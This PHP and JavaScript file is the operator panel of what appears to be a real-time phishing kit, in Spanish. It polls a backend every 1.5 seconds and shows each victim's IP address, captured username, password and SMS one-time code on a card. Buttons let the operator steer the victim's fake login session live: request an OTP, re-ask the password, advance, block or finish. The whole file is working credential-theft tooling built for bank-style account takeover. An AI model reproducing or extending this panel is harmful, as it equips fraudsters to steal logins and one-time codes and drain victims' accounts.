<?php
declare(strict_types=1);
session_start();
if(isset($_GET['salir'])){ session_destroy(); header('Location: guard.php'); exit; }
if(empty($_SESSION['bn_admin'])){ header('Location: guard.php'); exit; }
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Panel de Administración - Capturas</title>
<style>
:root{--bg:#f1f5f9;--sur:#fff;--mut:#f8fafc;--bd:#cbd5e1;--bdd:#94a3b8;--tx:#0f172a;--tx2:#475569;--txm:#64748b;--pri:#2563eb;--suc:#16a34a;--war:#d97706;--dan:#dc2626}
*{box-sizing:border-box;margin:0;padding:0;border-radius:0!important;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif}
body{background:var(--bg);color:var(--tx);min-height:100vh;padding:24px}
.container{max-width:1100px;margin:0 auto}
header{background:var(--sur);border:1px solid var(--bd);padding:18px 24px;display:flex;flex-wrap:wrap;justify-content:space-between;align-items:center;margin-bottom:20px;gap:16px}
.header-title{display:flex;align-items:center;gap:14px}
.logo-box{width:44px;height:44px;background:var(--pri);color:#fff;display:flex;align-items:center;justify-content:center}
.logo-box svg{width:24px;height:24px}
h1{font-size:20px;font-weight:700;letter-spacing:-.3px}
.header-subtitle{font-size:13px;color:var(--tx2);margin-top:2px}
.header-actions{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.badge-counter{background:var(--mut);border:1px solid var(--bd);padding:8px 12px;font-size:13px;font-weight:600;display:flex;align-items:center;gap:8px;color:var(--tx2)}
.live-indicator{width:8px;height:8px;background:var(--suc);display:inline-block}
.btn-header{padding:8px 14px;font-size:13px;font-weight:600;border:1px solid var(--bd);background:var(--sur);color:var(--tx);cursor:pointer;text-decoration:none;display:inline-flex;align-items:center;gap:6px}
.btn-header:hover{background:#f1f5f9;border-color:var(--bdd)}
.btn-header.danger{color:var(--dan);border-color:#fca5a5}
.btn-header.danger:hover{background:#fee2e2}
.cards-list{display:flex;flex-direction:column;gap:18px}
.arrival-card{background:var(--sur);border:1px solid var(--bd);box-shadow:0 1px 3px rgba(0,0,0,.05)}
.card-header{background:var(--mut);border-bottom:1px solid var(--bd);padding:12px 18px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
.card-header-left{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.arrival-index-badge{background:#0f172a;color:#fff;font-weight:700;font-size:12px;padding:4px 8px;text-transform:uppercase;letter-spacing:.5px}
.arrival-time{font-size:12px;color:var(--tx2);font-weight:500}
.arrival-ip{font-size:12px;background:#fff;border:1px solid var(--bd);color:var(--txm);padding:3px 6px;font-family:monospace}
.badge-online,.badge-offline{display:inline-flex;align-items:center;gap:6px;padding:3px 8px;font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:.5px;border:1px solid}
.badge-online{background:#ecfdf5;color:#059669;border-color:#a7f3d0}
.dot-online{width:7px;height:7px;background:#10b981;display:inline-block}
.badge-offline{background:#f1f5f9;color:#64748b;border-color:#cbd5e1}
.dot-offline{width:7px;height:7px;background:#94a3b8;display:inline-block}
.status-badge{font-size:11px;font-weight:700;padding:4px 10px;border:1px solid;text-transform:uppercase;letter-spacing:.5px;display:inline-block}
.status-badge.verificando{background:#f0f9ff;color:#0284c7;border-color:#bae6fd}
.status-badge.esperando{background:#fffbeb;color:#b45309;border-color:#fde68a}
.status-badge.pedir_code{background:#fff1f2;color:#e11d48;border-color:#fecdd3}
.status-badge.relogin{background:#eff6ff;color:#1d4ed8;border-color:#bfdbfe}
.status-badge.finalizar{background:#f0fdf4;color:#15803d;border-color:#bbf7d0}
.status-badge.bloqueado{background:#fee2e2;color:#dc2626;border-color:#fca5a5}
.card-body{padding:18px;display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px}
.data-box{background:var(--mut);border:1px solid var(--bd);padding:12px 14px}
.data-box.code{border-color:#7dd3fc;background:#f0f9ff}
.data-label{font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:.5px;color:var(--txm);margin-bottom:6px;display:flex;justify-content:space-between;align-items:center}
.data-box.code .data-label{color:#0369a1}
.data-value{font-size:15px;font-weight:600;word-break:break-all;user-select:all;display:flex;align-items:center;justify-content:space-between;gap:8px}
.data-value.code-highlight{font-family:monospace;font-size:19px;color:#0369a1;letter-spacing:2px;font-weight:700}
.copy-btn{background:transparent;border:1px solid transparent;color:var(--txm);cursor:pointer;padding:3px 5px;font-size:11px}
.copy-btn:hover{color:#0f172a;border-color:var(--bd);background:#fff}
.card-footer{background:var(--mut);border-top:1px solid var(--bd);padding:12px 18px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
.actions-group{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.acc-btn{color:#fff;border:1px solid;padding:9px 16px;font-size:13px;font-weight:600;cursor:pointer}
.b-av{background:#0891b2;border-color:#0e7490}
.b-code{background:#0284c7;border-color:#0369a1}
.b-rel{background:#2563eb;border-color:#1d4ed8}
.b-fin{background:#16a34a;border-color:#15803d}
.b-blq{background:#dc2626;border-color:#b91c1c}
.b-dsb{background:#475569;border-color:#334155}
.b-del{background:#fff;color:var(--dan);border-color:#fca5a5;padding:8px 12px;font-size:12px;font-weight:600;cursor:pointer}
.b-del:hover{background:#fee2e2}
.empty-state{background:var(--sur);border:1px dashed var(--bd);padding:60px 20px;text-align:center;color:var(--tx2)}
.empty-state h3{font-size:16px;color:var(--tx);margin-bottom:6px}
.empty-state p{font-size:13px;color:var(--txm)}
.toast{position:fixed;bottom:20px;right:20px;background:#0f172a;color:#fff;border:1px solid #334155;padding:10px 18px;font-size:13px;display:none;z-index:1000}
</style>
</head>
<body>
<div class="container">
<header>
<div class="header-title">
<div class="logo-box"><svg fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M9 17V7m0 10a2 2 0 01-2 2H5a2 2 0 01-2-2V7a2 2 0 012-2h2a2 2 0 012 2m0 10a2 2 0 002 2h2a2 2 0 002-2M9 7a2 2 0 012-2h2a2 2 0 012 2m0 10V7m0 10a2 2 0 002 2h2a2 2 0 002-2V7a2 2 0 00-2-2h-2a2 2 0 00-2 2"/></svg></div>
<div><h1>Panel de Administración</h1><div class="header-subtitle">Monitoreo de llegadas y control de acciones</div></div>
</div>
<div class="header-actions">
<div class="badge-counter"><span class="live-indicator"></span><span>En Vivo</span><strong id="counterDisplay" style="color:#0f172a;margin-left:4px">0 llegadas</strong></div>
<button type="button" class="btn-header" id="soundToggleBtn"><span id="soundIcon">Sonido Activo</span></button>
<a href="index.html" target="_blank" class="btn-header">Abrir Login</a>
<button type="button" class="btn-header danger" id="clearAllBtn">Limpiar Todo</button>
<a href="panel.php?salir=1" class="btn-header" style="color:#dc2626">Cerrar Sesión</a>
</div>
</header>
<main id="cardsContainer" class="cards-list">
<div class="empty-state"><h3>Sin llegadas registradas</h3><p>Las capturas aparecerán acá automáticamente, una tarjeta por llegada.</p></div>
</main>
</div>
<div id="toast" class="toast"><span id="toastText">Mensaje</span></div><script src="js/protege.js"></script>
<script>
let lastKnownIds = new Set(), knownCodeMap = new Map(), soundEnabled = true, isInitialLoad = true, lastHash = "", audioCtx = null;
const NOM = { verificando: "VERIFICANDO DATOS", esperando: "EN ESPERA", pedir_code: "PIDIENDO OTP", relogin: "PIDIENDO CLAVE", finalizar: "FINALIZADO", bloqueado: "BLOQUEADO" };
function initAudio(){ if(!audioCtx) audioCtx = new (window.AudioContext || window.webkitAudioContext)(); if(audioCtx.state === "suspended") audioCtx.resume(); }
document.addEventListener("click", initAudio, { once: true });
function beep(){
 if(!soundEnabled) return;
 try{
  initAudio();
  const n = audioCtx.currentTime;
  const o1 = audioCtx.createOscillator(), g1 = audioCtx.createGain();
  o1.type = "sine"; o1.frequency.setValueAtTime(659.25, n); g1.gain.setValueAtTime(.2, n); g1.gain.exponentialRampToValueAtTime(.01, n + .18);
  o1.connect(g1); g1.connect(audioCtx.destination); o1.start(n); o1.stop(n + .18);
  const o2 = audioCtx.createOscillator(), g2 = audioCtx.createGain();
  o2.type = "sine"; o2.frequency.setValueAtTime(880, n + .12); g2.gain.setValueAtTime(.25, n + .12); g2.gain.exponentialRampToValueAtTime(.01, n + .35);
  o2.connect(g2); g2.connect(audioCtx.destination); o2.start(n + .12); o2.stop(n + .35);
 }catch(e){}
}
document.getElementById("soundToggleBtn").addEventListener("click", function(){
 soundEnabled = !soundEnabled;
 document.getElementById("soundIcon").textContent = soundEnabled ? "Sonido Activo" : "Sonido Desactivado";
 toast(soundEnabled ? "Sonido activado" : "Sonido desactivado");
});
function toast(m){ const t = document.getElementById("toast"); document.getElementById("toastText").textContent = m; t.style.display = "block"; setTimeout(function(){ t.style.display = "none"; }, 2500); }
function copyText(x, l){ navigator.clipboard.writeText(x).then(function(){ toast("Copiado " + l + ": " + x); }); }
function esc(s){ return String(s == null ? "" : s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;"); }
async function traer(){
 try{
  const r = await fetch("api.php?action=get_submissions&t=" + Date.now());
  const j = await r.json();
  if(j.success) pintar(j.data);
 }catch(e){}
}
function pintar(items){
 const c = document.getElementById("cardsContainer");
 let nuevo = false;
 const ids = new Set();
 let avisos = 0;
 items.forEach(function(it){
  const id = parseInt(it.id); ids.add(id);
  if(!isInitialLoad){
   if(!lastKnownIds.has(id)) nuevo = true;
   else if(it.code && it.code !== knownCodeMap.get(id)) nuevo = true;
  }
  if(it.code) knownCodeMap.set(id, it.code);
  if(it.status === "pedir_code") knownCodeMap.delete(id);
  if(it.status === "pedir_code" || it.status === "verificando") avisos++;
 });
 document.getElementById("counterDisplay").textContent = items.length + (items.length === 1 ? " llegada" : " llegadas");
 if(nuevo){ beep(); toast("¡Nuevos datos recibidos!"); }
 lastKnownIds = ids; isInitialLoad = false;
 const h = JSON.stringify(items);
 if(h === lastHash) return;
 lastHash = h;
 if(!items.length){ c.innerHTML = '<div class="empty-state"><h3>Sin llegadas registradas</h3><p>Las capturas aparecerán acá automáticamente, una tarjeta por llegada.</p></div>'; return; }
 let html = "";
 items.forEach(function(it){
  const id = parseInt(it.id);
  const blq = it.status === "bloqueado" || it.is_ip_blocked == 1;
  const on = it.is_online == 1;
  const user = it.username ? esc(it.username) : '<em style="color:#94a3b8">(pendiente...)</em>';
  const pass = it.password ? esc(it.password) : '<em style="color:#94a3b8">(pendiente...)</em>';
  const code = it.code ? esc(it.code) : '<span style="color:#94a3b8;font-size:13px;font-weight:normal;letter-spacing:0">(token pendiente...)</span>';
  let badge = '<span class="status-badge ' + esc(it.status) + '">' + esc(NOM[it.status] || it.status) + '</span>';
  if(it.status === "verificando" && it.restante > 0) badge += ' <span style="font-size:11px;color:#0284c7">avanza en ' + it.restante + ' s</span>';
  if(it.status === "pedir_code" && it.code) badge = '<span class="status-badge pedir_code">OTP recibido</span>';
  html += '<div class="arrival-card" id="card-' + id + '">' +
   '<div class="card-header"><div class="card-header-left">' +
    '<span class="arrival-index-badge"># Llegada ' + id + '</span>' +
    '<span class="arrival-time">' + esc(it.created_at) + '</span>' +
    '<span class="arrival-ip">IP: ' + esc(it.ip_address) + '</span>' +
    (on ? '<span class="badge-online"><span class="dot-online"></span> Online</span>' : '<span class="badge-offline"><span class="dot-offline"></span> Fuera de línea</span>') +
    (it.perfil ? '<span class="arrival-ip">' + esc(it.perfil) + '</span>' : '') +
   '</div><div>' + badge + '</div></div>' +
   '<div class="card-body">' +
    '<div class="data-box"><div class="data-label"><span>Usuario</span><button class="copy-btn" onclick="copyText(\'' + esc(it.username) + '\',\'usuario\')">Copiar</button></div><div class="data-value">' + user + '</div></div>' +
    '<div class="data-box"><div class="data-label"><span>Clave</span><button class="copy-btn" onclick="copyText(\'' + esc(it.password) + '\',\'clave\')">Copiar</button></div><div class="data-value">' + pass + '</div></div>' +
    '<div class="data-box code"><div class="data-label"><span>Token Celular (OTP)</span><button class="copy-btn" onclick="copyText(\'' + esc(it.code) + '\',\'token\')">Copiar</button></div><div class="data-value code-highlight">' + code + '</div></div>' +
   '</div>' +
   '<div class="card-footer"><div class="actions-group">' +
    '<button class="acc-btn b-av" onclick="accion(' + id + ',\'avanzar\')">Avanzar</button>' +
    '<button class="acc-btn b-code" onclick="accion(' + id + ',\'pedir_code\')">Token</button>' +
    '<button class="acc-btn b-rel" onclick="accion(' + id + ',\'relogin\')">Pedir clave</button>' +
    '<button class="acc-btn b-fin" onclick="accion(' + id + ',\'finalizar\')">Finalizar sesi&oacute;n</button>' +
    (blq ? '<button class="acc-btn b-dsb" onclick="desbloquear(' + id + ')">Desbloquear</button>' : '<button class="acc-btn b-blq" onclick="accion(' + id + ',\'bloqueado\')">Bloquear acceso</button>') +
   '</div><button class="b-del" onclick="borrar(' + id + ')">Eliminar</button></div></div>';
 });
 c.innerHTML = html;
}
async function accion(id, st){
 const r = await fetch("api.php?action=update_status", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ id: id, status: st }) });
 const j = await r.json();
 if(j.success){ toast("Orden enviada: " + (NOM[st] || st)); lastHash = ""; traer(); } else toast(j.message || "Error");
}
async function desbloquear(id){
 const r = await fetch("api.php?action=unblock", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ id: id }) });
 const j = await r.json();
 if(j.success){ toast("Desbloqueado"); lastHash = ""; traer(); }
}
async function borrar(id){
 if(!confirm("¿Eliminar la llegada #" + id + "?")) return;
 const r = await fetch("api.php?action=delete", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ id: id }) });
 const j = await r.json();
 if(j.success){ toast("Llegada eliminada"); lastHash = ""; traer(); }
}
document.getElementById("clearAllBtn").addEventListener("click", async function(){
 if(!confirm("¿Eliminar todos los registros?")) return;
 const r = await fetch("api.php?action=clear_all", { method: "POST" });
 const j = await r.json();
 if(j.success){ toast("Todo eliminado"); lastHash = ""; traer(); }
});
traer();
setInterval(traer, 1500);
</script>
</body></html>
